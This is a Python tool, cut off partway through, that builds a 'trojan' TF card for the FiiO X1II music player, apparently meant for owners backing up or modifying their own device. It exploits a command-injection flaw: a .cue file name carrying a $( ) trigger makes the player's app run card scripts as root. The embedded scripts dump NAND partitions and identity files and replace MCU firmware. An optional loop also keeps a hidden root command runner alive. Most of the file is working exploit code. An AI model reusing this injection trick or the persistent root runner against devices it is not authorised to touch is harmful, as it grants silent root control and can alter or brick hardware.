#!/usr/bin/env python3
"""x1ii_trojan_card.py - build a TF card payload that makes a stock FiiO X1II run a shell
script as root (no disassembly, no flashing) and dump / back up its NAND.

How it works (all verified by static analysis of fifo-audio-app 1.7.2, see REPORT.md §14):
  * LoadFileDir() lists a folder; for every regular file ending in .cue/.CUE/.Cue that has a
    sibling audio file with the same base name it calls LoadCue(dir + "/" + name).
  * LoadCue() reads the first 4 bytes; if they are FF FE (UTF-16LE BOM) it does
        sprintf(cmd, "iconv -f unicodelittle -t utf-8 \\"%s\\" > /tmp/tmploadcue.txt", path);
        system_d(cmd);                     -> system-daemon -> system() as root
    The path is the raw file name: no filtering. Inside double quotes the shell still
    performs $( ) command substitution -> a file named   a$(COMMANDS).cue   runs COMMANDS.
  * Constraints on COMMANDS (FAT32 file names + system-daemon framing):
        no  /  (path separator)      -> navigate with  cd $HOME;cd mnt;cd mmc  (HOME=/ is set
                                         by busybox init and rcS never changes it)
        no  }  \\                     -> they would break the {system-command\\...} frame
        no  "chdir" substring        -> system-daemon would treat it as a directory change
        no  * ? " < > | :            -> forbidden by FAT anyway; so no redirection, use dd/cp
    The trigger therefore only runs  sh x1ii_dump.sh  from the card root, and that script
    (a normal file, no character restrictions) does the real work.
  * When it fires: browsing into the folder (file browser), going back up, or
    "Update Media lib" - i.e. the normal things one does after inserting a card.
    The app blocks in system_d() until the script finishes, so the UI freezes for the
    duration of the script. The hardware watchdog is NOT running (nothing opens
    /dev/jz_wdt), so a multi-minute dump is safe.

usage:
  x1ii_trojan_card.py make <card_root> [--full] [--backup] [--tools-dir DIR] [--oob] [--oob-bin F]
                                       [--all] [--watch] [--lrc] [--subdir NAME] [--info-only]
  x1ii_trojan_card.py show

  --full     ONE-SHOT full backup (recommended): one trigger writes x1ii_full/ with
             mtdN.data.img (dd) + oob/mtdN.oob.img (oobread) + oob/mtdN.badblocks.bin +
             rootfs.tar + conf.tar + etc_live.tar + tmp.tar + flat files + snapshot +
             md5sum.txt + DONE. Copies only work/mips_tools/oobread to x1ii_tools/.
             Does NOT merge on the device: merging data+OOB into mtdN.full.oob.img is done
             on the PC by tools/x1ii_oob_merge.py (streaming, seconds). ~220 MB on card,
             UI freeze ~10-12 min on the real device (NAND read ~0.6 MB/s).

  --backup   FULL data + filesystem backup: writes the backup script to x1ii_dump.sh and
             copies Debian mipsel mtd-utils (nanddump, nandwrite, mtd_debug, flash_erase,
             flash_eraseall, flash_info, flash_lock, flash_unlock) to <card_root>/x1ii_tools/.
             On the device the script produces x1ii_backup/:
               * system snapshot (/proc, dmesg, sysfs, ps, env, listings)
               * mtdN.data.img for mtd0..5 - dd data-only (ECC-corrected, physical layout,
                 2048 bytes per page, NO OOB)
               * (nanddump step: fails on the real device - the Ingenic kernel MTD ABI has
                 MEMGETINFO 0x40284d01 with a 40-byte struct while the Debian binary sends
                 the mainline 0x40204d01 -> ENOTTY; the script falls back to dd automatically,
                 so full.oob images are NOT produced here - use --oob for the OOB part)
               * rootfs.tar, conf.tar (/mnt/mtdblock7), etc_live.tar, tmp.tar
               * flat copies of Config.ini, sncode.ini, blemac.ini, blueconfig.ini,
                 playlast, mcusoft.txt, mcuother.txt
               * md5sum.txt, sizes/files listing, DONE marker
             NOTE: /dev/mtdblockN is Ingenic's FTL block driver (drivers/mtd/mtdblock-jz.c)
             and returns all 0xFF on this NAND layout - always use the char devices /dev/mtdN.
             On the real device: ~135 MB, UI freeze ~7 minutes. Re-running is a no-op once
             x1ii_backup/DONE exists (delete x1ii_backup/ on the card for a fresh copy).

  --oob      OOB-only companion dump (run after --backup on the same card): copies
             work/mips_tools/oobread (static MIPS32 ELF, built by tools/step76_build_oobread.py)
             to x1ii_tools/ and writes the OOB script to x1ii_dump.sh. On the device it writes
             x1ii_backup/oob/mtdN.oob.img (64 raw OOB bytes per page; expected sizes
             65536 / 131072 / 131072 / 2949120 / 589824 / 262144) + mtdN.badblocks.bin
             (u64 LE offsets) + md5sum.txt + DONE. ~4 MB, UI freeze ~3-4 min.
             Back on the PC run:  python tools/x1ii_oob_merge.py <x1ii_backup dir>
             to build mtdN.full.oob.img = data.img + oob.img interleaved (2048+64 per page).
"""
import argparse, os, shutil, struct, sys

TRIGGER = 'a$(cd $HOME;cd mnt;cd mmc;sh x1ii_dump.sh)'
FORBIDDEN = set('\\/:*?"<>|')
FAT_FORBIDDEN = set('\\/:*?"<>|') | {chr(c) for c in range(32)}

# Default location of the Debian mipsel mtd-utils binaries (verified against the device's
# glibc 2.6.1: NEEDED only libc.so.6 GLIBC_2.0/2.2, PT_INTERP /lib/ld.so.1, e_flags 0x1007).
_HERE = os.path.dirname(os.path.abspath(__file__))
DEFAULT_TOOLS_DIR = os.path.normpath(os.path.join(
    _HERE, '..', 'work', 'web', 'ingenic', 'debian_mtd', 'x2008', 'x', 'usr', 'sbin'))
DEFAULT_OOB_BIN = os.path.normpath(os.path.join(_HERE, '..', 'work', 'mips_tools', 'oobread'))
BACKUP_TOOLS = ('nanddump', 'nandwrite', 'mtd_debug', 'flash_erase', 'flash_eraseall',
                'flash_info', 'flash_lock', 'flash_unlock')

# ---------------------------------------------------------------------------------------
# full archival backup script (--backup)
# ---------------------------------------------------------------------------------------
BACKUP_SCRIPT = r"""#!/bin/sh
# X1II full NAND + filesystem archival backup.
# Runs as root via fifo-audio-app's .cue trigger (REPORT.md sections 14/16); cwd = TF card root
# (/mnt/mmc).  Output: x1ii_backup/ on the card.
#
# /dev/mtdblockN is Ingenic's FTL block driver (drivers/mtd/mtdblock-jz.c): on this NAND
# layout it only exposes "valid" blocks, so reads come back all 0xFF.  Use the char devices
# /dev/mtdN.  x1ii_tools/nanddump (Debian mipsel mtd-utils 20080508, glibc 2.2) dumps
# 2048 data + 64 OOB bytes per page.
# The UI freezes while this runs (the app blocks in system_d()).  The watchdog is not
# active (nothing opens /dev/jz_wdt), so a multi-minute block is safe.  Do NOT power off
# until x1ii_backup/DONE exists.

B=$(pwd)/x1ii_backup
mkdir -p "$B" || exit 1
if [ -f "$B/DONE" ]; then exit 0; fi
exec > "$B/backup.log" 2>&1
echo "== X1II backup start: $(date) =="
echo "pwd=$(pwd) HOME=$HOME"
id 2>&1
uname -a 2>&1
sync

# ---- 0. system snapshot
ls -la / > "$B/root_listing.txt" 2>&1
cat /proc/mtd > "$B/proc_mtd.txt" 2>&1
for f in cmdline version cpuinfo meminfo partitions devices filesystems interrupts mounts iomem ioports kallsyms; do
  cat "/proc/$f" > "$B/proc_$f.txt" 2>&1
done
[ -r /proc/yaffs ] && cat /proc/yaffs > "$B/proc_yaffs.txt" 2>&1
dmesg > "$B/dmesg_before.txt" 2>&1
ps > "$B/ps.txt" 2>&1
env > "$B/env.txt" 2>&1
ls -la /dev > "$B/dev.txt" 2>&1
ls -laR /sys/class/mtd > "$B/sys_class_mtd.txt" 2>&1
for f in name size offset erasesize writesize oobsize flags numeraseregions; do
  for g in /sys/class/mtd/mtd*/$f; do
    [ -e "$g" ] && echo "$g = $(cat "$g" 2>&1)"
  done
done > "$B/sys_class_mtd_values.txt" 2>&1
ls -la /usr/pv-project > "$B/pv_project_listing.txt" 2>&1
ls -laR /mnt/mtdblock7 > "$B/conf_listing.txt" 2>&1

# ---- 1. nanddump smoke test: 2 pages of mtd0 must give 2*(2048+64) = 4224 bytes
ND=./x1ii_tools/nanddump
ND_CMD=
if [ -x "$ND" ]; then
  ND_CMD="$ND"
elif [ -f "$ND" ]; then
  ND_CMD="/lib/ld.so.1 $ND"
fi
ND_OK=0
if [ -n "$ND_CMD" ]; then
  rm -f "$B/_nd_test.bin"
  $ND_CMD -f "$B/_nd_test.bin" -l 4096 /dev/mtd0 > "$B/_nd_test.log" 2>&1
  RC=$?
  TSZ=$(wc -c < "$B/_nd_test.bin" 2>/dev/null | tr -d ' ')
  echo "smoke test: exit=$RC size=$TSZ (expect 4224)"
  if [ "$RC" = "0" ] && [ "$TSZ" = "4224" ]; then
    ND_OK=1
  else
    cat "$B/_nd_test.log"
  fi
  rm -f "$B/_nd_test.bin" "$B/_nd_test.log"
else
  echo "x1ii_tools/nanddump missing on card -> no OOB dump possible, only dd data"
fi

# ---- 2. raw partition images (all 6 MTD partitions)
#   mtdN.full.oob.img    physical layout: 2048 data + 64 OOB per page, bad blocks = 0xFF
#   mtdN.logical.oob.img bad blocks skipped (the linear view YAFFS2 sees; mtd3, mtd5)
#   mtdN.data.img        dd data-only (same physical layout, includes bad-block pages)
for i in 0 1 2 3 4 5; do
  echo "== mtd$i $(date) =="
  if [ "$ND_OK" = "1" ]; then
    $ND_CMD -f "$B/mtd$i.full.oob.img" /dev/mtd$i 2>> "$B/nanddump.log"
    RC=$?
    echo "  full.oob exit=$RC size=$(wc -c < "$B/mtd$i.full.oob.img" 2>/dev/null)"
    if [ "$i" = "3" ] || [ "$i" = "5" ]; then
      $ND_CMD -b -f "$B/mtd$i.logical.oob.img" /dev/mtd$i 2>> "$B/nanddump.log"
      RC=$?
      echo "  logical  exit=$RC size=$(wc -c < "$B/mtd$i.logical.oob.img" 2>/dev/null)"
    fi
  fi
  dd if=/dev/mtd$i of="$B/mtd$i.data.img" bs=2048 conv=noerror,sync 2>> "$B/dd.log"
  RC=$?
  echo "  data(dd) exit=$RC size=$(wc -c < "$B/mtd$i.data.img" 2>/dev/null)"
  sync
done

# ---- 3. file-level backups
echo "== tar rootfs $(date) =="
(
  cd / || exit 1
  set --
  for n in * .*; do
    case "$n" in .|..) continue ;; esac
    [ -e "$n" ] || continue
    case "$n" in mnt|proc|sys|dev|tmp|var) continue ;; esac
    set -- "$@" "$n"
  done
  echo "rootfs tar members: $*"
  tar -cf "$B/rootfs.tar" "$@"
) 2>> "$B/tar.log"
RC=$?
echo "  rootfs.tar exit=$RC size=$(wc -c < "$B/rootfs.tar" 2>/dev/null)"
tar -cf "$B/conf.tar" -C /mnt/mtdblock7 . 2>> "$B/tar.log"
RC=$?
echo "  conf.tar exit=$RC size=$(wc -c < "$B/conf.tar" 2>/dev/null)"
tar -cf "$B/etc_live.tar" -C /etc . 2>> "$B/tar.log"
RC=$?
echo "  etc_live.tar exit=$RC size=$(wc -c < "$B/etc_live.tar" 2>/dev/null)"
tar -cf "$B/tmp.tar" -C /tmp . 2>> "$B/tar.log"
RC=$?
echo "  tmp.tar exit=$RC size=$(wc -c < "$B/tmp.tar" 2>/dev/null)"
sync

# ---- 4. flat copies of identity / config / MCU files
for f in /mnt/mtdblock7/Config.ini /mnt/mtdblock7/sncode.ini /mnt/mtdblock7/blemac.ini \
         /mnt/mtdblock7/blueconfig.ini /mnt/mtdblock7/playlast \
         /usr/pv-project/mcusoft.txt /usr/pv-project/mcuother.txt; do
  cp "$f" "$B/" 2>/dev/null && echo "copied $f"
done

dmesg > "$B/dmesg_after.txt" 2>&1

# ---- 5. listing, hashes, finish
cd "$B" || exit 1
ls -la > files.txt 2>&1
md5sum *.img *.tar *.txt *.log > md5sum.tmp 2>/dev/null
grep -v 'md5sum' md5sum.tmp | grep -v 'backup\.log$' > md5sum.txt
rm -f md5sum.tmp
echo "== md5sum entries: $(wc -l < md5sum.txt) =="
sync; sync
echo "== X1II backup done: $(date) =="
{ echo "done $(date)"; ls -la; } > DONE
sync
"""

FULL_SCRIPT = r"""#!/bin/sh
# X1II ONE-SHOT full backup: raw data + OOB + filesystem tars + system snapshot + md5.
# Runs as root via fifo-audio-app's .cue trigger; cwd = TF card root (/mnt/mmc).
# Output: x1ii_full/  (fresh directory; independent of x1ii_backup/ from older modes)
#
# Contents: mtdN.data.img (dd, 2048 B/page, ECC-corrected), oob/mtdN.oob.img
# (64 raw OOB bytes per page via x1ii_tools/oobread, static MIPS32 ELF speaking the
# Ingenic MTD ABI: MEMGETINFO 0x40284d01 / MEMREADOOB 0xc00c4d04 / MEMGETBADBLOCK
# 0x80084d0b), oob/mtdN.badblocks.bin (u64 LE), rootfs.tar, conf.tar, etc_live.tar,
# tmp.tar, flat config/MCU files, system snapshot, md5sum.txt, DONE.
# (Debian nanddump is not used: it sends mainline MEMGETINFO 0x40204d01 -> ENOTTY.)
#
# Real device: ~220 MB written, UI freezes ~10-12 min (dd ~0.6 MB/s on /dev/mtdN plus
# OOB ioctl pass plus tar/md5). Watchdog is NOT active (nothing opens /dev/jz_wdt).
# Do NOT power off until x1ii_full/DONE exists.
# On the PC afterwards:
#   python tools/x1ii_oob_merge.py <x1ii_full dir>    -> mtdN.full.oob.img (2048+64/page)
#   python tools/x1ii_backup_verify.py <x1ii_full dir>

B=$(pwd)/x1ii_full
mkdir -p "$B/oob" || exit 1
if [ -f "$B/DONE" ]; then exit 0; fi
exec > "$B/backup.log" 2>&1
echo "== X1II one-shot full backup start: $(date) =="
echo "pwd=$(pwd) HOME=$HOME"
id 2>&1
uname -a 2>&1
O=./x1ii_tools/oobread
OOB_OK=0
if [ -f "$O" ] && [ -x "$O" ]; then OOB_OK=1; else echo "WARNING: x1ii_tools/oobread missing or not executable"; fi
sync

# ---- 0. system snapshot
ls -la / > "$B/root_listing.txt" 2>&1
cat /proc/mtd > "$B/proc_mtd.txt" 2>&1
for f in cmdline version cpuinfo meminfo partitions devices filesystems interrupts mounts iomem ioports kallsyms; do
  cat "/proc/$f" > "$B/proc_$f.txt" 2>&1
done
[ -r /proc/yaffs ] && cat /proc/yaffs > "$B/proc_yaffs.txt" 2>&1
dmesg > "$B/dmesg_before.txt" 2>&1
ps > "$B/ps.txt" 2>&1
env > "$B/env.txt" 2>&1
ls -la /dev > "$B/dev.txt" 2>&1
ls -laR /sys/class/mtd > "$B/sys_class_mtd.txt" 2>&1
for f in name size offset erasesize writesize oobsize flags numeraseregions; do
  for g in /sys/class/mtd/mtd*/$f; do
    [ -e "$g" ] && echo "$g = $(cat "$g" 2>&1)"
  done
done > "$B/sys_class_mtd_values.txt" 2>&1
ls -la /usr/pv-project > "$B/pv_project_listing.txt" 2>&1
ls -laR /mnt/mtdblock7 > "$B/conf_listing.txt" 2>&1
sync

# ---- 1. per-partition raw dumps: data (dd) + OOB (oobread) + bad blocks
for i in 0 1 2 3 4 5; do
  echo "== mtd$i $(date) =="
  dd if=/dev/mtd$i of="$B/mtd$i.data.img" bs=2048 conv=noerror,sync 2>> "$B/dd.log"
  RC=$?
  echo "  data(dd) exit=$RC size=$(wc -c < "$B/mtd$i.data.img" 2>/dev/null)"
  if [ "$OOB_OK" = "1" ]; then
    "$O" /dev/mtd$i "$B/oob/mtd$i.oob.img" "$B/oob/mtd$i.badblocks.bin" 2>> "$B/oobread.log"
    RC=$?
    SZ=$(cat /sys/class/mtd/mtd$i/size 2>/dev/null)
    P=$((${SZ:-0} / 2048))
    EXP=$((P * 64))
    GOT=$(wc -c < "$B/oob/mtd$i.oob.img" 2>/dev/null | tr -d ' ')
    NB=$(wc -c < "$B/oob/mtd$i.badblocks.bin" 2>/dev/null | tr -d ' ')
    echo "  oob exit=$RC size=$SZ pages=$P expected=$EXP got=$GOT badlist_bytes=$NB"
  fi
  sync
done

# ---- 2. file-level backups
echo "== tar rootfs $(date) =="
(
  cd / || exit 1
  set --
  for n in * .*; do
    case "$n" in .|..) continue ;; esac
    [ -e "$n" ] || continue
    case "$n" in mnt|proc|sys|dev|tmp|var) continue ;; esac
    set -- "$@" "$n"
  done
  echo "rootfs tar members: $*"
  tar -cf "$B/rootfs.tar" "$@"
) 2>> "$B/tar.log"
RC=$?
echo "  rootfs.tar exit=$RC size=$(wc -c < "$B/rootfs.tar" 2>/dev/null)"
tar -cf "$B/conf.tar" -C /mnt/mtdblock7 . 2>> "$B/tar.log"
RC=$?
echo "  conf.tar exit=$RC size=$(wc -c < "$B/conf.tar" 2>/dev/null)"
tar -cf "$B/etc_live.tar" -C /etc . 2>> "$B/tar.log"
RC=$?
echo "  etc_live.tar exit=$RC size=$(wc -c < "$B/etc_live.tar" 2>/dev/null)"
tar -cf "$B/tmp.tar" -C /tmp . 2>> "$B/tar.log"
RC=$?
echo "  tmp.tar exit=$RC size=$(wc -c < "$B/tmp.tar" 2>/dev/null)"
sync

# ---- 3. flat copies of identity / config / MCU files
for f in /mnt/mtdblock7/Config.ini /mnt/mtdblock7/sncode.ini /mnt/mtdblock7/blemac.ini \
         /mnt/mtdblock7/blueconfig.ini /mnt/mtdblock7/playlast \
         /usr/pv-project/mcusoft.txt /usr/pv-project/mcuother.txt; do
  cp "$f" "$B/" 2>/dev/null && echo "copied $f"
done

dmesg > "$B/dmesg_after.txt" 2>&1

# ---- 4. listings, hashes, finish
cd "$B" || exit 1
ls -la > files.txt 2>&1
( cd oob && ls -la > files.txt 2>&1
  md5sum *.img *.bin > md5sum.tmp 2>/dev/null
  grep -v 'md5sum' md5sum.tmp > md5sum.txt
  rm -f md5sum.tmp )
md5sum *.img *.tar *.txt *.log > md5sum.tmp 2>/dev/null
grep -v 'md5sum' md5sum.tmp | grep -v 'backup\.log$' > md5sum.txt
rm -f md5sum.tmp
echo "== md5sum entries: $(wc -l < md5sum.txt) (oob: $(wc -l < oob/md5sum.txt 2>/dev/null)) =="
sync; sync
echo "== X1II one-shot full backup done: $(date) =="
{ echo "done $(date)"; ls -la; } > DONE
sync
"""

MCUSENS_SCRIPT = r"""#!/bin/sh
# X1II MCU touch-wheel sensitivity patch installer.
# Runs as root via fifo-audio-app's .cue trigger; cwd = TF card root (/mnt/mmc).
# Installs x1ii_tools/mcusoft.sens.txt -> /usr/pv-project/mcusoft.txt and sets
# [OTHERS] MCUUPDATE=1 + SENSITIVITY=<pre> in /mnt/mtdblock7/Config.ini.
# Next boot the app's own MCU updater flashes the MSP430 via its ROM BSL (no signature),
# shows "正在更新程序" -> "程序更新成功" and reboots.  Then open
# 系统设置 -> 转盘灵敏度 and press ONCE: value changes <pre> -> <target> and sends
# the patched preset to the MCU.
# Output: x1ii_mcusens/ (backup/, log.txt, verify.txt, DONE or FAILED)
B=$(pwd)/x1ii_mcusens
SRC=./x1ii_tools/mcusoft.sens.txt
DST=/usr/pv-project/mcusoft.txt
CFG=/mnt/mtdblock7/Config.ini
NEW=/tmp/x1ii_Config.ini.new
PRE=__PRE__
TARGET_LABEL=__TARGET_LABEL__
PRE_LABEL=__PRE_LABEL__

mkdir -p "$B/backup" || exit 1
if [ -f "$B/DONE" ]; then exit 0; fi
exec > "$B/log.txt" 2>&1
echo "== X1II MCU sensitivity patch start: $(date) =="
echo "pwd=$(pwd) HOME=$HOME target=$TARGET_LABEL pre=$PRE_LABEL($PRE)"
id 2>&1
uname -a 2>&1
sync

fail() {
  echo "FAILED: $*"
  echo "failed $(date): $*" > "$B/FAILED"
  sync
  exit 1
}

[ -f "$SRC" ] || fail "missing card file $SRC"
[ -f "$DST" ] || fail "missing $DST"
[ -f "$CFG" ] || fail "missing $CFG"
[ -w "$DST" ] || fail "$DST not writable (rootfs ro?)"
[ -w "$CFG" ] || fail "$CFG not writable (/mnt/mtdblock7 not mounted?)"

# ---- 0. backup live files to the card
cp "$DST" "$B/backup/mcusoft.orig.txt" || fail "backup mcusoft failed"
cp "$CFG" "$B/backup/Config.ini.orig" || fail "backup Config.ini failed"
( cd "$B/backup" && md5sum mcusoft.orig.txt Config.ini.orig > md5sum.txt )
echo "backup ok: mcusoft=$(wc -c < "$B/backup/mcusoft.orig.txt")B Config.ini=$(wc -c < "$B/backup/Config.ini.orig")B"

# ---- 1. install patched MCU firmware text
rm -f "$DST.new"
cp "$SRC" "$DST.new" || fail "cp $SRC -> $DST.new failed"
sync
mv "$DST.new" "$DST" || fail "mv $DST.new -> $DST failed"
sync
M1=$(md5sum "$SRC"); M1=${M1%% *}
M2=$(md5sum "$DST"); M2=${M2%% *}
echo "mcusoft md5: card=$M1 device=$M2"
[ "$M1" = "$M2" ] || fail "mcusoft md5 mismatch after copy"
echo "mcusoft size: card=$(wc -c < "$SRC") device=$(wc -c < "$DST")"

# ---- 2. rewrite Config.ini: [OTHERS] MCUUPDATE=1 + SENSITIVITY=<pre>, rest unchanged
HAD_OTH=0; IN_OTH=0; FOUND_U=0; FOUND_S=0
rm -f "$NEW"
while IFS= read -r line || [ -n "$line" ]; do
  line=$(printf '%s' "$line" | tr -d '\r')
  case "$line" in
    \[*)
      if [ "$IN_OTH" = "1" ]; then
        if [ "$FOUND_U" = "0" ]; then printf 'MCUUPDATE=1\n' >> "$NEW"; FOUND_U=1; fi
        if [ "$FOUND_S" = "0" ]; then printf 'SENSITIVITY=%s\n' "$PRE" >> "$NEW"; FOUND_S=1; fi
        IN_OTH=0
      fi
      if [ "$line" = "[OTHERS]" ]; then IN_OTH=1; HAD_OTH=1; fi
      ;;
  esac
  if [ "$IN_OTH" = "1" ]; then
    case "$line" in
      MCUUPDATE=*) line="MCUUPDATE=1"; FOUND_U=1 ;;
      SENSITIVITY=*) line="SENSITIVITY=$PRE"; FOUND_S=1 ;;
    esac
  fi
  printf '%s\n' "$line" >> "$NEW"
done < "$CFG"
if [ "$IN_OTH" = "1" ]; then
  if [ "$FOUND_U" = "0" ]; then printf 'MCUUPDATE=1\n' >> "$NEW"; FOUND_U=1; fi
  if [ "$FOUND_S" = "0" ]; then printf 'SENSITIVITY=%s\n' "$PRE" >> "$NEW"; FOUND_S=1; fi
fi
if [ "$HAD_OTH" = "0" ]; then
  printf '[OTHERS]\nMCUUPDATE=1\nSENSITIVITY=%s\n' "$PRE" >> "$NEW"
  FOUND_U=1; FOUND_S=1
fi
[ "$FOUND_U" = "1" ] && [ "$FOUND_S" = "1" ] || fail "Config.ini rewrite did not find/insert keys"
grep -q '^MCUUPDATE=1$' "$NEW" || fail "new Config.ini has no MCUUPDATE=1"
grep -q "^SENSITIVITY=$PRE\$" "$NEW" || fail "new Config.ini has no SENSITIVITY=$PRE"
rm -f "$CFG.new"
cp "$NEW" "$CFG.new" || fail "cp to $CFG.new failed"
mv "$CFG.new" "$CFG" || fail "mv $CFG.new -> $CFG failed"
rm -f "$NEW"
sync

# ---- 3. verify on-device state and leave evidence on the card
M3=$(md5sum "$DST"); M3=${M3%% *}
{
  echo "== verify $(date) =="
  echo "card mcusoft md5: $M1"
  echo "device mcusoft md5: $M3"
  grep '^MCUUPDATE=' "$CFG"
  grep '^SENSITIVITY=' "$CFG"
  echo "Config.ini lines: $(wc -l < "$CFG")"
  echo "mcusoft bytes: $(wc -c < "$DST")"
} > "$B/verify.txt" 2>&1
cat "$B/verify.txt"
sync

if [ "$M1" = "$M3" ] && grep -q '^MCUUPDATE=1$' "$CFG" && grep -q "^SENSITIVITY=$PRE\$" "$CFG"; then
  echo "== MCU sensitivity patch armed: $(date) =="
  echo "Next: reboot the player. Boot shows MCU update progress -> success -> auto reboot."
  echo "Then: System Settings -> Wheel sensitivity -> press ONCE ($PRE_LABEL -> $TARGET_LABEL)."
  { echo "DONE $(date)"; echo "target=$TARGET_LABEL pre=$PRE_LABEL"; cat "$B/verify.txt"; } > "$B/DONE"
else
  fail "final verify failed"
fi
sync
"""

OOB_SCRIPT = r"""#!/bin/sh
# X1II NAND OOB-only dump. Companion to the data dump already on the card:
#   <card>/x1ii_full/mtd0.data.img exists -> writes x1ii_full/oob/   (completes a --full run)
#   otherwise                             -> writes x1ii_backup/oob/ (companion to --backup)
# Runs as root via the .cue trigger; cwd = TF card root (/mnt/mmc).
#
# Why not nanddump: the Ingenic kernel uses a custom MTD userspace ABI
#   MEMGETINFO = 0x40284d01 (struct mtd_info_user = 40 bytes, u64 size)
#   MEMERASE   = 0x80104d02 (struct erase_info_user = 16 bytes)
# Debian mipsel mtd-utils send the mainline 32-byte-struct MEMGETINFO 0x40204d01 -> ENOTTY.
# x1ii_tools/oobread (built by tools/step76_build_oobread.py) is a static MIPS32 ELF that
# talks the device's real ABI and uses only MEMGETINFO / MEMREADOOB (0xc00c4d04) /
# MEMGETBADBLOCK (0x80084d0b). It writes 64 raw OOB bytes per page (bad block pages:
# 0xFF, offset appended as u64 LE to mtdN.badblocks.bin).
# NOTE: MIPS open flags differ from x86: O_CREAT=0x100, O_TRUNC=0x200 (the first oobread
# build used 0x241 = x86 values and failed with ENOENT; fixed to 0x301).
# After copying back to the PC run:
#   python tools/x1ii_oob_merge.py <x1ii_full dir>
# to build mtdN.full.oob.img = data.img + oob.img interleaved (2048+64 bytes per page).
if [ -f "$(pwd)/x1ii_full/mtd0.data.img" ]; then
  D=x1ii_full/oob
else
  D=x1ii_backup/oob
fi
B=$(pwd)/$D
mkdir -p "$B" || exit 1
if [ -f "$B/DONE" ]; then exit 0; fi
exec > "$B/oob.log" 2>&1
echo "== X1II OOB dump start: $(date) dir=$D =="
echo "pwd=$(pwd) HOME=$HOME"
id 2>&1
uname -a 2>&1
O=./x1ii_tools/oobread
if [ ! -f "$O" ]; then echo "x1ii_tools/oobread missing on card"; exit 1; fi
if [ ! -x "$O" ]; then echo "x1ii_tools/oobread is not executable"; exit 1; fi
sync
for i in 0 1 2 3 4 5; do
  echo "== mtd$i $(date) =="
  "$O" /dev/mtd$i "$B/mtd$i.oob.img" "$B/mtd$i.badblocks.bin"
  RC=$?
  SZ=$(cat /sys/class/mtd/mtd$i/size 2>/dev/null)
  P=$((${SZ:-0} / 2048))
  EXP=$((P * 64))
  GOT=$(wc -c < "$B/mtd$i.oob.img" 2>/dev/null | tr -d ' ')
  NB=$(wc -c < "$B/mtd$i.badblocks.bin" 2>/dev/null | tr -d ' ')
  echo "  oobread exit=$RC size=$SZ pages=$P expected=$EXP got=$GOT badlist_bytes=$NB"
  sync
done
dmesg > "$B/dmesg_after.txt" 2>&1
cd "$B" || exit 1
ls -la > files.txt 2>&1
md5sum *.img *.bin *.txt *.log > md5sum.tmp 2>/dev/null
grep -v 'md5sum' md5sum.tmp | grep -v 'oob\.log$' > md5sum.txt
rm -f md5sum.tmp
echo "== md5sum entries: $(wc -l < md5sum.txt) =="
sync; sync
echo "== X1II OOB dump done: $(date) =="
{ echo "done $(date)"; ls -la; } > DONE
sync
"""

DUMP_SCRIPT = r"""#!/bin/sh
# X1II no-disassembly dump (light version). Executed as root by fifo-audio-app
# (LoadCue -> system_d -> system()).  The trigger has already cd'ed into the TF card root
# (/mnt/mmc), so relative paths work.
# NOTE: /dev/mtdblockN is the JZ FTL block driver and reads all 0xFF on this NAND layout;
#       use the char device /dev/mtdN.  For full archival dumps (data+OOB, files) use
#       x1ii_trojan_card.py make <card> --backup instead.
D=x1ii_dump
mkdir -p "$D"
if [ -f "$D/DONE" ]; then exit 0; fi          # already done (browsing up/down re-triggers us)
exec > "$D/run.log" 2>&1
echo "== start: $(date) =="
echo "== id / uname =="; id; uname -a
echo "== env =="; env
echo "== mounts =="; cat /proc/mounts
echo "== /proc/mtd =="; cat /proc/mtd
echo "== cmdline =="; cat /proc/cmdline
echo "== version =="; cat /proc/version
echo "== cpuinfo =="; cat /proc/cpuinfo
echo "== meminfo =="; cat /proc/meminfo
echo "== ps =="; ps
echo "== dmesg =="; dmesg
echo "== /dev listing =="; ls -l /dev > "$D/dev_listing.txt" 2>&1; echo ok
echo "== /sys/class/mtd =="; ls -lR /sys/class/mtd > "$D/sys_class_mtd.txt" 2>&1
for f in /sys/class/mtd/mtd*/name /sys/class/mtd/mtd*/size /sys/class/mtd/mtd*/offset \
         /sys/class/mtd/mtd*/erasesize /sys/class/mtd/mtd*/writesize /sys/class/mtd/mtd*/oobsize \
         /sys/class/mtd/mtd*/flags /sys/class/mtd/mtd*/numeraseregions; do
  echo "$f = $(cat $f 2>&1)"
done > "$D/sys_class_mtd_values.txt"
# ---- raw partition images (data only, no OOB; use --backup for data+OOB via nanddump)
__DUMP_PARTS__
# ---- CONF partition (mounted at /mnt/mtdblock7): whole tree as tarball + listing + the identity files
tar czf "$D/mtd5_conf_files.tgz" -C /mnt/mtdblock7 . 2>&1
ls -laR /mnt/mtdblock7 > "$D/mtd5_conf_listing.txt" 2>&1
for f in Config.ini sncode.ini blemac.ini author blueconfig.ini playlast; do
  cp "/mnt/mtdblock7/$f" "$D/" 2>/dev/null
done
# ---- also the live /etc (tmpfs copy of the rootfs etc) and the app's own log-ish files
tar czf "$D/etc_live.tgz" -C /etc . 2>&1
__WATCH__sync
echo "== end: $(date) =="
echo done > "$D/DONE"
"""

WATCH = """# optional: keep a tiny command runner alive: drop a file named cmd.sh into the card root,
# it is executed (as root) within a second or two and renamed cmd.done
( while true; do
    if [ -f cmd.sh ]; then sh cmd.sh; mv cmd.sh cmd.done 2>/dev/null; fi
    sleep 2
  done ) &
"""

DUMP_PARTS = """for i in __MTD_LIST__; do
  echo "== dd /dev/mtd$i (char device, data only) =="
  dd if=/dev/mtd$i of="$D/mtd$i.img" bs=2048 conv=noerror,sync
done
"""
INFO_ONLY = """echo "(--info-only: partition dumps skipped)"
"""


def check_name(n):
    bad = [c for c in n if c in FAT_FORBIDDEN]
    if bad:
        sys.exit('forbidden characters in name: %r' % bad)
    if len(n) > 255:
        sys.exit('name too long for FAT (%d)' % len(n))
    if '}' in n or '\\' in n or 'chdir' in n:
        sys.exit('name would break the system-daemon frame')
    if n != n.strip() or n.endswith('.'):
        sys.exit('FAT names cannot start/end with a space or end with a dot')


def minimal_flac():
    """42-byte valid-but-empty FLAC (STREAMINFO only) so the media scanner's TagLib is happy."""
    bits = (format(4096, '016b') + format(4096, '016b') + format(0, '024b') * 2 +
            format(44100, '020b') + format(1, '03b') + format(15, '05b') + format(0, '036b') + '0' * 128)
    si = int(bits, 2).to_bytes(34, 'big')
    return b'fLaC' + b'\x80\x00\x00\x22' + si


def write(path, data):
    if isinstance(data, bytes):
        with open(path, 'wb') as f:
            f.write(data)
    else:
        with open(path, 'w', encoding='utf-8', newline='\n') as f:
            f.write(data)
    print('  wrote %-60s %6d bytes' % (os.path.basename(path), os.path.getsize(path)))


def make(card, mtds, watch, lrc, subdir, info_only=False, backup=False, tools_dir=None,
